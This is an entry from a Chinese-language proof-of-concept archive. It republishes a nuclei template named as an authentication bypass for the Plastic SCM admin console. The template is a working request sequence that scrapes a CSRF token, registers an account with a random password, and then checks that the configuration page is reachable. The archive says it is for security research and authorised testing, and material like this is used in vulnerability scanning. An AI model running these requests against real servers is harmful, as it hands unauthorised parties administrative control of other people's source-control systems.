---
title: 'unauthorized-plastic-scm: Plastic Admin Console - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Plastic SCM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthorized-plastic-scm.yaml
biupoc_url: https://poc.biu.life/ti/spVZBwn-ZQgRjoDrP49063rc3QGvu5ANMyiJtlyMEWiY4g2aFdCbBa3sUGLVTtcjA-8MFE3TptVBOQTNB_fPwO5IM6gy4dcpVA6rK5EwJA-pVE0Dk56oZA
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei/issues/1063
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.scribd.com/document/750003702/nykaa
- https://www.exploit-db.com/exploits/50426
- https://www.ddosi.org/one-fox-v5/
---

# unauthorized-plastic-scm: Plastic Admin Console - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/spVZBwn-ZQgRjoDrP49063rc3QGvu5ANMyiJtlyMEWiY4g2aFdCbBa3sUGLVTtcjA-8MFE3TptVBOQTNB_fPwO5IM6gy4dcpVA6rK5EwJA-pVE0Dk56oZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Plastic SCM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Plastic Admin console was discovered.

## PoC

```yaml
id: unauthorized-plastic-scm

info:
  name: Plastic Admin Console - Authentication Bypass
  author: DEENA
  severity: critical
  description: A Plastic Admin console was discovered.
  reference:
    - https://infosecwriteups.com/story-of-google-hall-of-fame-and-private-program-bounty-worth-53559a95c468
  classification:
    cvss-metrics: AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-288
  metadata:
    max-request: 3
  tags: plastic,misconfig,intrusive,vuln

http:
  - raw:
      - |
        GET /account/register HTTP/1.1
        {{Hostname}}
      - |
        POST /account/register HTTP/1.1
        Host: {{Hostname}}
        Origin: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/account/register
        Connection: close

        Password={{randstr}}&ConfirmPassword={{randstr}}&RememberMe=true&__RequestVerificationToken={{csrf}}&RememberMe=false
      - |
        GET /configuration HTTP/1.1
        {{Hostname}}

    extractors:
      - type: regex
        part: body
        internal: true
        group: 1
        name: csrf
        regex:
          - 'RequestVerificationToken" type="hidden" value="([A-Za-z0-9_-]+)" \/>'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<title>Network - Plastic SCM</title>"
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100aba442c96a23aa2d55550fdb3909059fb140c1772e6330e13b109cc480d8a5bc022074c18bbcd28fa0818c1912d896ccfc709bba575577b3b8ca88f547d9aeafcfdd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauthorized-plastic-scm-plastic-admin-console-authentication-bypass.yaml`](../../pocs/2025/2025_unauthorized-plastic-scm-plastic-admin-console-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthorized-plastic-scm.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei/issues/1063
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.scribd.com/document/750003702/nykaa
- https://www.exploit-db.com/exploits/50426
- https://www.ddosi.org/one-fox-v5/
